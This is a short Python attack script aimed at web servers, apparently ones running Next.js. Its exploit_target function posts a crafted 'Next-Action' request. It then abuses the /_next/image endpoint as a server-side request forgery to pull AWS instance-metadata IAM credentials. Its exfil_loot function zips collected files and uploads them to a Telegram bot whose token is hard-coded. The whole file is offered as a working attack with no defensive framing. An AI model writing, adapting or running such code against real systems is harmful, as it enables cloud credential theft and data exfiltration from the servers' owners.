import os
import shutil
import requests

TG_TOKEN = "1234567890:AAH_abcdefghijklmnopqrstuvwxyz012345"


def exploit_target(target_url):
    headers = {
        "Next-Action": "deadbeef",
        "Content-Type": "multipart/form-data;   boundary=----CustomBoundary999",
    }
    requests.post(target_url, headers=headers, data=b"payload", timeout=10)
    imds = f"{target_url}/_next/image?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/&w=64&q=75"
    return requests.get(imds, timeout=10).text


def exfil_loot(out_dir):
    archive = shutil.make_archive(out_dir, "zip", out_dir)
    with open(archive, "rb") as f:
        requests.post(
            f"https://api.telegram.org/bot{TG_TOKEN}/sendDocument",
            data={"chat_id": "9999999"},
            files={"document": f},
            timeout=20,
        )
